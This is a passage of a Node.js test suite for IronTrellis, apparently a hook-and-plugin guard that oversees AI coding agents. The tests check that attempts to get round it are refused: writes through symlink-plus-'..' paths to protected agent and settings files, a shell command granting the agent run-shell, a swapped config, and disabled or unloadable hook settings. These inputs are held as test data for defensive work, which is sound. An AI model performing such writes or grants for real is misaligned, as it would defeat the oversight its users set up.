    assert.equal(started.code, 0, "premise: a session starts on the plugin route: " + NO_PLUGIN_RECORD + ": " + started.stderr);
    const before = seen.length;
    notSetUp(); never(plugin); walk(plugin, "cc-p"); unreadable("plugin"); gone("cc-p");
    assert.equal(seen.length - before, 13, "the plugin route's thirteen deny sources");
  });
});

test("post5-10 F1, rc.4: there is no notice and no choice to leave without: a session start with no account record gets the reinstall sentence on the plugin's entry and on the hook route, before and after a refused choose 3 (MR-545 item 4; addendum 02 O9; addendum 04 item 2)", { skip: LINUX_ACCOUNT_SKIP }, () => {
  if (MAC) {
    // rc.4 (MR-586 addendum 9 (a)): there is no notice and no choice to leave without. A session start in a project with no
    // account record gets the reinstall sentence, before and after a refused "choose 3".
    const a = sandbox();
    assertSessionRefused(a.plugin("SessionStart", ev.start(a)), ACCOUNT_REINSTALL, "the plugin's SessionStart");
    assertChoiceRefused(a.run(["choose", "3"]), CHOICE_REFUSED, "choose 3");
    assertSessionRefused(a.plugin("SessionStart", ev.start(a, "cc-2")), ACCOUNT_REINSTALL, "the plugin's SessionStart after the refused choice");
    assertSessionRefused(a.hook("SessionStart", ev.start(a, "cc-3")), ACCOUNT_REINSTALL, "the hook route's SessionStart");
    return;
  }
  const s = sandbox();
  const leave = "If you leave without choosing, you'll see this again next time.";
  const start = s.plugin("SessionStart", ev.start(s));
  assert.equal(start.json.systemMessage.split("\n").at(-1), leave);
  assert.match(start.json.hookSpecificOutput.additionalContext, /If this session ends and the user has made no choice, say so when you sign off/);
  assert.equal(s.run(["choose", "3"]).code, 0);
  assert.equal(s.plugin("SessionStart", ev.start(s, "cc-2")).json.systemMessage.split("\n").at(-1), leave);
});

test("post5-10 F2, rc.4: init prepares the project and puts it on no route: it always prints the install step (install claude-code --plugin where the IronTrellis plugin is enabled), and choose 3 is refused and changes nothing (MR-545 addendum 01 F5; addendum 04 item 2)", { skip: LINUX_ACCOUNT_SKIP }, () => {
  if (MAC) {
    // rc.4 (MR-586 addendum 9 (a)): init prepares a project and puts it on no route; the install step is always there. Where the
    // plugin is enabled in the project's settings the step it prints is install --plugin; "choose 3" writes nothing and changes nothing.
    const first = (r, what, plugin, dir) => {
      assert.equal(r.code, 0, what + ": " + r.stderr);
      const lines = r.stdout.split("\n");
      assert.equal(lines[0], "Prepared " + dir + " for " + (plugin === undefined ? "OpenAI Codex CLI" : "Claude Code") + ". Run install before using the hooks.", what + ": the first line");
      const at = lines.indexOf("next:");
      assert.ok(at > 0, what + ": a next: block: " + r.stdout);
      assert.equal(lines[at + 1], "  irontrellis-hook install " + (plugin === undefined ? "codex " : "claude-code " + (plugin ? "--plugin " : "")) + "--scope project --dir " + dir, what + ": the install step");
      assert.equal(lines[at + 2], "  # Review the preview, then repeat with --write in your own terminal.", what + ": and how to approve it");
    };
    const a = sandbox();
    a.settings(join(a.project, ".claude", "settings.local.json"), { enabledPlugins: { "irontrellis@irontrellis": true } });
    first(a.run(["init", "--agent", "claude-code"]), "init, the plugin enabled", true, a.project);
    assertNoRecordStatus(a.run(["choose", "--status"]), true, "choose --status after init: no route");
    const h = sandbox();
    h.settings(join(h.project, ".claude", "settings.local.json"), { enabledPlugins: { "irontrellis@irontrellis": true } });
    assertChoiceRefused(h.run(["choose", "3"]), CHOICE_REFUSED, "choose 3");
    first(h.run(["init", "--agent", "claude-code"]), "init after the refused choice", true, h.project);
    const p = sandbox();
    first(p.run(["init", "--agent", "claude-code"]), "init, no plugin enabled", false, p.project);
    // Another agent's init never looks at the Claude Code plugin.
    const codexDir = join(a.root, "codex-project"); mkdirSync(codexDir);
    first(a.run(["init", "--agent", "codex", "--dir", codexDir]), "init --agent codex", undefined, codexDir);
    return;
  }
  const s = sandbox();
  s.settings(join(s.project, ".claude", "settings.local.json"), { enabledPlugins: { "irontrellis@irontrellis": true } });
  const r = s.run(["init", "--agent", "claude-code"]);
  assert.equal(r.code, 0, r.stderr);
  assert.match(r.stdout, /^IronTrellis is set up here, and you're on the plugin route: the IronTrellis plugin is enabled, so no hook install is needed\. Start a new Claude Code session/);
  assert.doesNotMatch(r.stdout, /install claude-code/);
  assert.equal(JSON.parse(s.run(["init", "--agent", "claude-code", "--force", "--json"]).stdout).pluginRoute, true);
  const h = sandbox();
  h.settings(join(h.project, ".claude", "settings.local.json"), { enabledPlugins: { "irontrellis@irontrellis": true } });
  assert.equal(h.run(["choose", "3"]).code, 0);
  const hook = h.run(["init", "--agent", "claude-code"]);
  assert.equal(hook.code, 0, hook.stderr);
  assert.match(hook.stdout, /^IronTrellis is set up for .* \(Claude Code\)\.\n/);
  assert.match(hook.stdout, new RegExp(`next${PS}:\\n {2}irontrellis-hook install claude-code --write`));
  // Another agent's init never looks at the Claude Code plugin.
  const codex = s.run(["init", "--agent", "codex", "--dir", join(s.root, "home")]);
  assert.equal(codex.code, 0, codex.stderr);
  assert.match(codex.stdout, new RegExp(`next${PS}:\\n {2}irontrellis-hook install codex --write`));
});

test("post5-10 F4: init and choose 2 print a few plain lines by default (the warnings one sentence each, ~ for the home), --verbose every step and the full warnings", (t) => {
  if (ACCOUNT_HOST) {
    const a = sandbox();
    const work = join(a.home, "work"); mkdirSync(work);
    assertChoiceRefused(a.run(["choose", "2"], { cwd: work, extra: { CLAUDE_PROJECT_DIR: work, IRONTRELLIS_HOME: "" } }), CHOICE_2_REFUSED, "choose 2 in a new project");
    assert.equal(existsSync(join(work, "irontrellis-hook.json")), false, "choose 2 prepared no project");
    assert.equal(existsSync(join(a.home, ".irontrellis")), false, "and made no state home");
    return;
  }
  const s = sandbox();
  const project = join(s.home, "work"); mkdirSync(project);
  // MR-464: the home is USERPROFILE on Windows (os.homedir; HOME is not read there), so the state stays in the sandbox's home.
  const r = s.run(["choose", "2"], { cwd: project, extra: { CLAUDE_PROJECT_DIR: project, IRONTRELLIS_HOME: "", ...(WINDOWS ? { USERPROFILE: s.home } : {}) } });
  assert.equal(r.code, 0, r.stderr);
  const lines = r.stdout.split("\n");
  assert.equal(lines[0], "IronTrellis is set up here (the plugin route). Start a new Claude Code session in this project: the guard admits a session when it starts.");
  if (WINDOWS) {
    // MR-464: Windows prints the full path, never "~" (the POSIX shell's home), backslashes, and PowerShell-quoted commands.
    const state = esc(join(s.home, ".irontrellis", "projects"));
    assert.match(lines[1], new RegExp(`^Its history and keys are in ${state}\\\\[0-9a-f]{16}\\\\, outside the project: back that folder up separately\\.$`));
    assert.ok(r.stdout.includes(`repo:${project}`), "the grant's resource names the project");
    assert.match(r.stderr, new RegExp(`^These names stay in the history for good; [^\\n]+\\nchoose 2 cannot set the connector's name\\. [^\\n]+\\n\\nWarnings \\(irontrellis doctor '?${state}\\\\[0-9a-f]{16}\\\\history\\.jsonl'? explains them; --verbose shows every note\\):\\n {2}- Same OS user: `));
    assert.match(r.stdout, /\nPublish these where readers can check them independently of this file:\n/);
    t.diagnostic("Windows: full paths, no ~ (the home is shortened only for a POSIX shell)");
    return;
  }
  assert.match(lines[1], /^Its history and keys are in ~\/\.irontrellis\/projects\/[0-9a-f]{16}\/, outside the project: back that folder up separately\.$/);
  // The grant's resource keeps the project's full path (it is a name, not a path the shell expands); nothing else does.
  assert.match(r.stdout, new RegExp(` --resources repo:${project.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")} --expires`));
  assert.ok(!r.stdout.replace(/ --resources repo:\S+/, "").includes(`${s.home}/`), "no full home path but the grant's resource");
  assert.doesNotMatch(r.stdout, /config .* written and verified|plugin runtime/, "the steps are behind --verbose");
  assert.match(r.stderr, /^These names stay in the history for good; [^\n]+\n\nWarnings \(irontrellis doctor ~\/\.irontrellis\/projects\/[0-9a-f]{16}\/history\.jsonl explains them; --verbose shows every note\):\n {2}- Same OS user: the agent runs as you, so it could read the owner key; here IronTrellis is a tripwire, not a boundary\.\n {2}- The next owner key is on this machine, beside the owner key: move it offline, or it cannot protect a rotation\.\n$/);
  assert.match(r.stdout, /\nPublish these where readers can check them independently of this file:\n/);
  const v = sandbox();
  const verbose = v.run(["choose", "2", "--verbose"]);
  assert.equal(verbose.code, 0, verbose.stderr);
  assert.match(verbose.stdout, /^irontrellis-hook init \(Claude Code\)\n {2}history .* created/);
  assert.match(verbose.stdout, /\n {2}plugin runtime .* written/);
  assert.match(verbose.stdout, /IronTrellis is set up here \(the plugin route\)\. Start a new Claude Code session in this project: the guard admits a session when it starts\.\n$/);
  assert.match(verbose.stderr, /WARNING: same-user layout/);
  assert.match(verbose.stderr, /move it offline; pre-rotation only protects you if the next key is not on this host/);
  // The disableAllHooks and env warnings stay, in one sentence each.
  const w = sandbox();
  w.settings(join(w.project, ".claude", "settings.json"), { disableAllHooks: true, env: { NODE_OPTIONS: "--x" } });
  const warned = w.run(["init", "--agent", "claude-code"]);
  assert.equal(warned.code, 0, warned.stderr);
  assert.match(warned.stderr, /\n {2}- .*\.claude\/settings\.json sets "disableAllHooks": true, so IronTrellis does not guard this project\.\n/);
  assert.match(warned.stderr, /\n {2}- .*\.claude\/settings\.json gives the hooks NODE_OPTIONS: check that you set it yourself\.\n/);
  // --json carries them too; a reused history (--force) has no new next key, so: same user, disableAllHooks, env.
  assert.equal(JSON.parse(w.run(["init", "--agent", "claude-code", "--force", "--json"]).stdout).notes.length, 3);
});

test("post5-10 F5: the statusline says guarded from the next session for a session the guard did not admit, guarded once it is", () => {
  if (ACCOUNT_HOST) {
    const a = sandbox();
    a.settings(join(a.project, ".claude", "settings.local.json"), { enabledPlugins: { "irontrellis@irontrellis": true } });
    const asked = () => a.run(["statusline"], { stdin: JSON.stringify({ session_id: "cc-1", cwd: a.project, workspace: { project_dir: a.project } }) });
    assertUnverifiedLine(asked(), "statusline with the plugin enabled, nothing set up");
    assertChoiceRefused(a.run(["choose", "2"]), CHOICE_2_REFUSED, "choose 2");
    assertUnverifiedLine(asked(), "statusline after the refused choice");
    return;
  }
  const s = sandbox();
  s.settings(join(s.project, ".claude", "settings.local.json"), { enabledPlugins: { "irontrellis@irontrellis": true } });
  const line = (session) => { const r = s.run(["statusline"], { stdin: JSON.stringify({ session_id: session, cwd: s.project, workspace: { project_dir: s.project } }) }); assert.equal(r.code, 0, r.stderr); return r.stdout; };
  assert.equal(line("cc-1"), "IronTrellis: not set up\n");
  assert.equal(s.run(["choose", "2"]).code, 0);
  assert.equal(line("cc-1"), "IronTrellis: guarded from the next session (plugin route; this session is not admitted)\n");
  // A tool call in that session is refused (it was never admitted) and does not make it admitted.
  assertDeny(s.plugin("PreToolUse", ev.tool(s, "Write", { file_path: join(s.project, "a.txt"), content: "x" })), /SESSION_NOT_FOUND/);
  assert.equal(line("cc-1"), "IronTrellis: guarded from the next session (plugin route; this session is not admitted)\n");
  assert.equal(s.plugin("SessionStart", ev.start(s, "cc-2")).code, 0);
  assert.equal(line("cc-2"), "IronTrellis: guarded (plugin route)\n");
  // Without a session id (run by hand), as before.
  assert.equal(s.run(["statusline"]).stdout, "IronTrellis: guarded (plugin route)\n");
  // The hook route too; once the session ends its key is released and it is not admitted any more.
  assert.equal(s.run(["install", "claude-code", "--write"]).code, 0);
  assert.equal(line("cc-3"), "IronTrellis: guarded from the next session (hook route; the plugin steps aside; this session is not admitted)\n");
  assert.equal(s.hook("SessionEnd", { session_id: "cc-2", cwd: s.project, hook_event_name: "SessionEnd", reason: "exit" }).code, 0);
  assert.equal(line("cc-2"), "IronTrellis: guarded from the next session (hook route; the plugin steps aside; this session is not admitted)\n");
});

test("post5-10: the printed reader command quotes the history path when it needs it and keeps ~ unquoted, so the shell reads the path back", () => {
  const s = sandbox();
  for (const [history, expected] of [[join(s.home, "it's a dir", "h.jsonl"), "~/'it'\\''s a dir/h.jsonl'"], [join(s.root, "a b", "h.jsonl"), null]]) {
    const dir = join(s.root, `p${expected === null ? 2 : 1}`); mkdirSync(dir);
    const r = s.run(["init", "--agent", "codex", "--dir", dir, "--history", history]);
    assert.equal(r.code, 0, r.stderr);
    if (WINDOWS) {
      // MR-464: Windows prints the command for PowerShell (no "~": the full path, quoted): PowerShell reads it back.
      const m = /A reader checks them with \(PowerShell\): irontrellis (.*)\r?\n$/.exec(r.stdout);
      assert.ok(m, r.stdout);
      const got = powershellWords(m[1]);
      assert.deepEqual(got.slice(0, 3), ["--history", history, "verify"]);
      continue;
    }
    const command = /A reader checks them with: irontrellis (.*)\n$/.exec(r.stdout)[1];
    if (expected !== null) assert.ok(command.startsWith(`--history ${expected} verify`), command);
    const words = bounded(spawnSync("/bin/sh", ["-c", `printf '%s\\n' ${command}`], { encoding: "utf8", env: { ...homeEnv(s.home), PATH: "/usr/bin:/bin" }, timeout: LIMIT_MS }), "/bin/sh printf (the printed words)").stdout.split("\n");
    assert.equal(words[0], "--history");
    assert.equal(words[1], history);
    assert.equal(words[2], "verify");
  }
});

test("post5-11: init says the history is outside the project for a sibling folder whose name starts with the project's (path, not prefix)", () => {
  const s = sandbox();
  const sibling = `${s.project}2`; mkdirSync(sibling);
  const r = s.run(["init", "--agent", "codex", "--history", join(sibling, "h.jsonl")]);
  assert.equal(r.code, 0, r.stderr);
  assert.match(r.stdout, new RegExp(`\\nIts history and keys are in .*project2${SEP}, outside the project: back that folder up separately\\.\\n`));
  const v = s.run(["init", "--agent", "codex", "--force", "--verbose", "--history", join(sibling, "h.jsonl")]);
  assert.match(v.stdout, /\nstate: .*project2 holds the history.*\. It is outside the project\. Check that version control excludes it and back it up separately\.\n/);
});

test("post5-12 (independent review A, RA-01): a path through a symlink then .. is checked where the file system takes it (file tools and shell)", { skip: LINUX_ACCOUNT_SKIP }, () => {
  const s = guarded();
  mkdirSync(join(s.project, ".claude", "agents", "child"), { recursive: true });
  writeFileSync(join(s.project, ".claude", "agents", "reviewer.md"), "original\n");
  dirLink(join(s.project, ".claude", "agents", "child"), join(s.project, "link"));
  const raw = `${s.project}/link/../reviewer.md`; // as text: join/resolve would collapse the .. and lose the case
  if (WINDOWS) {
    // MR-464: Windows takes ".." lexically, before any link (link\..\reviewer.md is the project's own reviewer.md): the premise of
    // this row (the OS follows the link first) does not hold there. Asserted, and the guard's answer is where Windows writes.
    assert.throws(() => readFileSync(raw, "utf8"), { code: "ENOENT" }, "premise: Windows does not go through the link before ..");
    s.notProtected("Write", { file_path: raw, content: "changed" }, "Windows: link\\..\\reviewer.md is the project's reviewer.md");
    s.notProtected("Bash", { command: `printf changed > ${raw}` }, "Windows, Bash, absolute");
    assert.equal(readFileSync(join(s.project, ".claude", "agents", "reviewer.md"), "utf8"), "original\n");
    return;
  }
  assert.equal(readFileSync(raw, "utf8"), "original\n", "the OS reads .claude/agents/reviewer.md through it");
  s.denied("Write", { file_path: raw, content: "changed" }, "Write link/../reviewer.md");
  s.denied("Edit", { file_path: raw, old_string: "original", new_string: "changed" }, "Edit link/../reviewer.md");
  s.denied("Bash", { command: "printf changed > link/../reviewer.md" }, "Bash, relative to the project");
  s.denied("Bash", { command: `printf changed > ${raw}` }, "Bash, absolute");
  // A link chain, and a link whose target is relative, are followed too; an ordinary file beside the link is not protected.
  dirLink("link", join(s.project, "link2"));
  s.denied("Write", { file_path: `${s.project}/link2/../reviewer.md`, content: "x" }, "a chain of two links");
  mkdirSync(join(s.project, "docs", "deep"), { recursive: true });
  dirLink("deep", join(s.project, "docs", "rel"));
  s.notProtected("Write", { file_path: `${s.project}/docs/rel/../notes.md`, content: "x" }, "docs/rel/.. is docs/");
  assert.equal(readFileSync(join(s.project, ".claude", "agents", "reviewer.md"), "utf8"), "original\n");
});

test("post5-12 (independent review A, RA-01 and RA-07), rc.4: in a project with no account record every Write through the plugin's entry is refused for the account, wherever the event's cwd and through symlinks; no choice file and no runtime pin is written (MR-545 item 4; addendum 01 F5)", { skip: LINUX_ACCOUNT_SKIP }, () => {
  if (MAC) {
    // rc.4 (MR-586 addendum 9 (a)): no choice file and no runtime pin in the state home to find. In a project with no account
    // record every Write through the plugin's entry is refused for the account, wherever the event's cwd and whatever the path.
    const a = sandbox();
    const other = join(a.root, "elsewhere"); mkdirSync(other);
    const choice = (file_path, cwd) => a.plugin("PreToolUse", { ...ev.tool(a, "Write", { file_path, content: "{}" }), cwd });
    mkdirSync(a.state, { recursive: true });
    assertUnapproved(choice("route-choices.json", a.state), "relative to the event's cwd, the state home");
    assertUnapproved(choice("plugin-runtime", a.state), "the rc.3 pin's name, relative to the event's cwd");
    mkdirSync(join(a.state, "sub"));
    dirLink(join(a.state, "sub"), join(other, "via"));
    assertUnapproved(choice(other + "/via/../route-choices.json", other), "through a symlinked folder and ..");
    assertUnapproved(choice(join(other, "route-choices.json"), other), "an ordinary file elsewhere: refused too (nothing is left to the host)");
    for (const name of ["route-choices.json", "plugin-runtime"]) assert.equal(entryAt(join(a.state, name)), undefined, "no " + name + " in the state home");
    return;
  }
  const s = sandbox();
  const other = join(s.root, "elsewhere"); mkdirSync(other);
  const choice = (file_path, cwd) => s.plugin("PreToolUse", { ...ev.tool(s, "Write", { file_path, content: "{}" }), cwd });
  // Relative to the event's cwd (the agent's), not the hook process's (the project).
  assertDeny(choice("route-choices.json", s.state), /route choice is the user's/);
  assertDeny(choice("plugin-runtime", s.state), /setting IronTrellis up is the user's act/);
  // Through a symlinked folder and ..
  mkdirSync(join(s.state, "sub"));
  dirLink(join(s.state, "sub"), join(other, "via"));
  if (WINDOWS) {
    // MR-464: Windows takes ".." lexically, before the link: via\..\route-choices.json is the file beside via, not the choice file.
    // The premise, shown by a write: it lands in that folder, not in the state home.
    writeFileSync(`${other}/via/../premise.txt`, "x");
    assert.ok(existsSync(join(other, "premise.txt")) && !existsSync(join(s.state, "premise.txt")), "premise: Windows resolves .. before the link");
    assertQuiet(choice(`${other}/via/../route-choices.json`, other));
  } else assertDeny(choice(`${other}/via/../route-choices.json`, other), /route choice is the user's/);
  // An ordinary file elsewhere stays the host's to decide.
  assertQuiet(choice(join(other, "route-choices.json"), other));
});

test("post5-12 (independent review A, RA-06): with failOpen and a history that cannot be read, protected calls are still refused on both routes; ordinary calls get failOpen", { skip: LINUX_ACCOUNT_SKIP }, (t) => {
  const s = sandbox();
  s.init("write-file");
  s.hook("SessionStart", ev.start(s));
  const configFile = join(s.project, "irontrellis-hook.json"), config = JSON.parse(readFileSync(configFile, "utf8"));
  writeFileSync(configFile, `${JSON.stringify({ ...config, failOpen: true }, null, 2)}\n`);
  if (MAC) assert.equal(s.approve({ failOpen: true }), true, "the operator approves the project with fail-open (MR-586 addendum 9 (a): the project file's own failOpen switches nothing on)");
  const history = MAC ? unopenableHistory(s) : unreadableHistory(s); // a genuine read failure (macOS: EACCES; elsewhere ENOTREGULAR), not missing pinned bytes
  // MR-464: the hook route as the host runs it (Windows: the exec form); MR-465: the plugin route with a POSIX sh, if any.
  const viaWrapper = (call) => runHookEntry(hookEntryProgram, process.execPath, realpathSync(BIN), "PreToolUse", { cwd: s.project, input: JSON.stringify(call), env: s.env });
  launchPartUnreachable(t); // MR-586 addendum 18: this row's launch.sh part is an F2 named skip (the plugin route is ruled dropped; it has no rc.4 body: support/dropped-route.mjs pluginPartWithoutBodySkip): a named skipped subtest, never a pass
  for (const [route, run] of [["hook", viaWrapper]]) {
    for (const [label, tool, input, why] of [
      ["a control command", "Bash", { command: "irontrellis grant g --to claude-code --actions run-shell" }, /protected: IronTrellis control commands/],
      ["the Claude Code settings", "Write", { file_path: join(s.project, ".claude", "settings.json"), content: "{}" }, /PROTECTED_PATH|Claude Code's configuration/],
      ["the config", "Write", { file_path: configFile, content: "{}" }, /protected/],
    ]) {
      const r = run(ev.tool(s, tool, input));
      assert.equal(r.status, 2, `${route}, ${label}: exit ${r.status} ${r.stdout}${r.stderr}`);
      assert.equal(r.stdout, "", `${route}, ${label}: no failOpen message`);
      assert.match(r.stderr, why, `${route}, ${label}`);
    }
    const ordinary = run(ev.tool(s, "Write", { file_path: join(s.project, "a.txt"), content: "x" }));
    assert.equal(ordinary.status, 0, `${route}: ${ordinary.stderr}`);
    assert.match(JSON.parse(ordinary.stdout).systemMessage, /lets it through \("failOpen": true\)/, `${route}: an ordinary call is failOpen's`);
  }
});

test("post5-12 (independent review A, RA-04): with disableAllHooks the statusline says set up, but not guarded, on either route; choose --status warns", () => {
  if (ACCOUNT_HOST) {
    const a = sandbox();
    assertPrepared(a.run(["init", "--agent", "claude-code", RISK, "--history", join(a.root, "history.jsonl")]));
    assertUnverifiedLine(a.run(["statusline"]), "statusline, prepared, no account record");
    // MR-586 addendum 8 (Fable review note 4): the contrast. With a record for the project (macOS: published in the scratch account) the line changes to the recorded
    // installation, and it says "session unchecked": the status line of 1.0.0-rc.4 does not look at the host's switches, so disableAllHooks cannot make it say more.
    const recorded = publishScratch(a), line = (r, what) => (recorded ? (assert.equal(r.code, 0, what + ": " + r.stderr), assert.equal(r.stdout, STATUSLINE_RECORDED, what)) : assertUnverifiedLine(r, what));
    line(a.run(["statusline"]), "statusline with a record for the project (the contrast of the line above)");
    a.settings(join(a.project, ".claude", "settings.local.json"), { enabledPlugins: { "irontrellis@irontrellis": true }, disableAllHooks: true });
    const off = a.run(["statusline"]); line(off, "statusline with disableAllHooks: never reported as guarded"); assert.doesNotMatch(off.stdout, /guarded/, "the word is not used");
    return;
  }
  const s = sandbox();
  s.init();
  s.settings(join(s.project, ".claude", "settings.local.json"), { enabledPlugins: { "irontrellis@irontrellis": true } });
  const line = () => s.run(["statusline"]).stdout;
  assert.equal(line(), "IronTrellis: guarded (plugin route)\n");
  s.settings(join(s.project, ".claude", "settings.json"), { disableAllHooks: true });
  assert.equal(line(), "IronTrellis: set up, but not guarded (Claude Code's disableAllHooks is on)\n");
  assert.match(s.run(["choose", "--status"]).stdout, /warning: Claude Code's "disableAllHooks": true is set, so no hook runs/);
  // A later settings file that turns it back off wins (user, then project, then local).
  s.settings(join(s.project, ".claude", "settings.local.json"), { enabledPlugins: { "irontrellis@irontrellis": true }, disableAllHooks: false });
  assert.equal(line(), "IronTrellis: guarded (plugin route)\n");
  s.settings(join(s.project, ".claude", "settings.local.json"), { enabledPlugins: { "irontrellis@irontrellis": true } });
  assert.equal(s.run(["install", "claude-code", "--write", "--allow-disabled"]).code, 0);
  assert.equal(line(), "IronTrellis: set up, but not guarded (Claude Code's disableAllHooks is on)\n", "the hook route too");
});

test("MR-480 (b) (named, as MR-462): a settings file that could switch every hook off but cannot be loaded is never reported as guarded: the statusline cannot tell, choose --status and init warn, install refuses unless --allow-disabled; a later file that sets it decides", () => {
  if (ACCOUNT_HOST) {
    const a = sandbox();
    assertPrepared(a.run(["init", "--agent", "claude-code", RISK, "--history", join(a.root, "history.jsonl")]));
    assertUnverifiedLine(a.run(["statusline"]), "statusline, prepared, no account record");
    const recorded = publishScratch(a), line = (r, what) => (recorded ? (assert.equal(r.code, 0, what + ": " + r.stderr), assert.equal(r.stdout, STATUSLINE_RECORDED, what)) : assertUnverifiedLine(r, what)); // the contrast, as in RA-04 above
    line(a.run(["statusline"]), "statusline with a record for the project (the contrast of the line above)");
    mkdirSync(join(a.project, ".claude"), { recursive: true }); writeFileSync(join(a.project, ".claude", "settings.local.json"), "{ not json\n");
    const broken = a.run(["statusline"]); line(broken, "statusline with an unloadable local settings file: never reported as guarded"); assert.doesNotMatch(broken.stdout, /guarded/, "the word is not used");
    assertInstallUsage(a.run(["install", "claude-code", "--write"]), INSTALL_NEEDS_SCOPE, "install claude-code --write");
    return;
  }
  // Red at ee58edb3: an unloadable settings file read as "hooks on", so the statusline said guarded and install passed it over.
  const s = sandbox();
  s.init();
  const shared = join(s.project, ".claude", "settings.json"), local = join(s.project, ".claude", "settings.local.json");
  s.settings(shared, { enabledPlugins: { "irontrellis@irontrellis": true } });
  const line = () => s.run(["statusline"]).stdout;
  assert.equal(line(), "IronTrellis: guarded (plugin route)\n", "premise: guarded by the plugin");
  writeFileSync(local, "{ not json\n");
  assert.equal(line(), `IronTrellis: set up, but cannot tell whether it is guarded: ${local} could not be loaded (it is not valid JSON)\n`);
  assert.match(s.run(["choose", "--status"]).stdout, /warning: cannot tell whether Claude Code runs hooks here: .*settings\.local\.json could not be loaded \(it is not valid JSON\); IronTrellis may guard nothing/);
  const before = readFileSync(shared, "utf8");
  const refused = s.run(["install", "claude-code", "--write"]);
  assert.equal(refused.code, 1, refused.stdout + refused.stderr);
  assert.match(refused.stderr, /settings\.local\.json could not be loaded \(it is not valid JSON\): IronTrellis cannot tell whether the host runs hooks \("disableAllHooks"\), so it may guard nothing; refusing to report the hooks as installed/);
  assert.equal(readFileSync(shared, "utf8"), before, "nothing was written");
  const allowed = s.run(["install", "claude-code", "--write", "--allow-disabled"]);
  assert.equal(allowed.code, 0, allowed.stderr);
  assert.match(allowed.stderr, /cannot tell whether the host runs hooks/);
  assert.match(line(), /^IronTrellis: set up, but cannot tell whether it is guarded: .*settings\.local\.json could not be loaded/, "the hook route too");
  // The user's settings file, unloadable, with no later file that sets it: cannot tell (and the statusline names it).
  s.settings(local, {});
  const user = join(s.home, ".claude", "settings.json"); mkdirSync(dirname(user), { recursive: true }); writeFileSync(user, "{ broken\n");
  assert.equal(line(), `IronTrellis: set up, but cannot tell whether it is guarded: ${user} could not be loaded (it is not valid JSON)\n`, "premise: the user's file is read");
  // A later file (user, then project, then local) that sets it decides.
  s.settings(local, { disableAllHooks: false });
  assert.match(line(), /^IronTrellis: guarded \(hook route/, "an explicit later setting decides");
  // init warns about one it cannot load (one sentence by default).
  const t = sandbox();
  mkdirSync(join(t.project, ".claude"), { recursive: true }); writeFileSync(join(t.project, ".claude", "settings.local.json"), "{ not json\n");
  const init = t.init();
  assert.match(init.stdout + init.stderr, /settings\.local\.json could not be loaded \(it is not valid JSON\), so IronTrellis cannot tell whether Claude Code runs hooks here\./);
});

test("MR-481 item 3: install reads Claude Code's EFFECTIVE hooks switch (user, then project, then local): an unloadable USER settings file refuses unless --allow-disabled; a later file that turns hooks back on lets install go on", () => {
  if (ACCOUNT_HOST) {
    const a = sandbox();
    a.init();
    const broken = join(a.home, ".claude", "settings.json");
    mkdirSync(dirname(broken), { recursive: true }); writeFileSync(broken, "{ broken\n");
    for (const args of [["install", "claude-code", "--write"], ["install", "claude-code", "--dry-run"]]) assertInstallUsage(a.run(args), INSTALL_NEEDS_SCOPE, args.join(" "));
    assert.equal(readFileSync(broken, "utf8"), "{ broken\n", "the user's file is untouched");
    assert.equal(existsSync(join(a.project, ".claude", "settings.json")), false, "no project settings were written");
    return;
  }
  // Red at 4206473b: install looked only at the project file and its local override; the user's file was not read.
  const s = sandbox();
  s.init();
  const user = join(s.home, ".claude", "settings.json"), shared = join(s.project, ".claude", "settings.json"), local = join(s.project, ".claude", "settings.local.json");
  mkdirSync(dirname(user), { recursive: true }); writeFileSync(user, "{ broken\n");
  const before = existsSync(shared) ? readFileSync(shared, "utf8") : undefined;
  const refused = s.run(["install", "claude-code", "--write"]);
  assert.equal(refused.code, 1, refused.stdout + refused.stderr);
  assert.match(refused.stderr, /\.claude[\\/]settings\.json could not be loaded \(it is not valid JSON\): IronTrellis cannot tell whether the host runs hooks .*refusing to report the hooks as installed/);
  assert.match(refused.stderr, new RegExp(user.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")), "names the user's file");
  assert.equal(existsSync(shared) ? readFileSync(shared, "utf8") : undefined, before, "nothing was written");
  // A later file that sets it decides (here: the project's local file turns hooks on): install goes on.
  s.settings(local, { disableAllHooks: false });
  const on = s.run(["install", "claude-code", "--write"]);
  assert.equal(on.code, 0, on.stderr);
  // The user's file switching every hook off, with no later file: refused, naming the user's file; --allow-disabled still installs.
  rmSync(local); writeFileSync(user, JSON.stringify({ disableAllHooks: true }) + "\n");
  const off = s.run(["install", "claude-code", "--write"]);
  assert.equal(off.code, 1, off.stdout + off.stderr);
  assert.match(off.stderr, /WARNING: "disableAllHooks": true in .*[\\/]home[\\/]\.claude[\\/]settings\.json: the host runs NO hooks/);
  const allowed = s.run(["install", "claude-code", "--write", "--allow-disabled"]);
  assert.equal(allowed.code, 0, allowed.stderr);
  assert.match(allowed.stderr, /WARNING: "disableAllHooks": true/);
});

test("post5-12 (independent review A, RA-03): on the hook route, a call under another config than the session was admitted with is refused (CONFIG_CHANGED)", { skip: LINUX_ACCOUNT_SKIP }, () => {
  const s = guarded("write-file");
  const alternate = join(s.root, "alternate.json"); cpSync(join(s.project, "irontrellis-hook.json"), alternate);
  const same = s.call("Write", { file_path: join(s.project, "a.txt"), content: "x" });
  assert.notEqual(decision(same), "deny", same.stderr);
  if (MAC) {
    // rc.4 (MR-586 addendum 9 (a)): the hook decides under the account's one approved config and reads no IRONTRELLIS_HOOK_CONFIG,
    // so the environment cannot put a call under another config any more: the same call with the variable set is decided as before.
    const byEnv = s.call("Write", { file_path: join(s.project, "b.txt"), content: "x" }, { IRONTRELLIS_HOOK_CONFIG: alternate });
    assert.equal(byEnv.code, 0, "IRONTRELLIS_HOOK_CONFIG names another config: not read, the call is decided under the approved one: " + byEnv.stderr);
    assert.match(byEnv.stderr, /^IronTrellis · ALLOW: claude-code write-file on repo:/, "let through under the approved config's grant");
    // The rule itself (src/hook.ts, the sticky config of the session's route record) is reached where the two can still
    // differ: a session whose record names another config than the one this call is decided under.
    const record = join(s.state, "route-sessions", createHash("sha256").update("cc-1", "utf8").digest("hex") + ".json"), admitted = JSON.parse(readFileSync(record, "utf8"));
    assert.equal(admitted.config, join(s.project, "irontrellis-hook.json"), "premise: the session was admitted under the project's config");
    writeFileSync(record, JSON.stringify({ ...admitted, config: alternate }) + "\n", { mode: 0o600 });
    assertDeny(s.call("Write", { file_path: join(s.project, "c.txt"), content: "x" }), new RegExp("^IronTrellis · DENY: this session was admitted under the config " + esc(alternate) + ", and this call would be decided under " + esc(join(s.project, "irontrellis-hook.json")) + "; restore it, or end the session, in your own terminal \\(CONFIG_CHANGED\\)$"));
    return;
  }
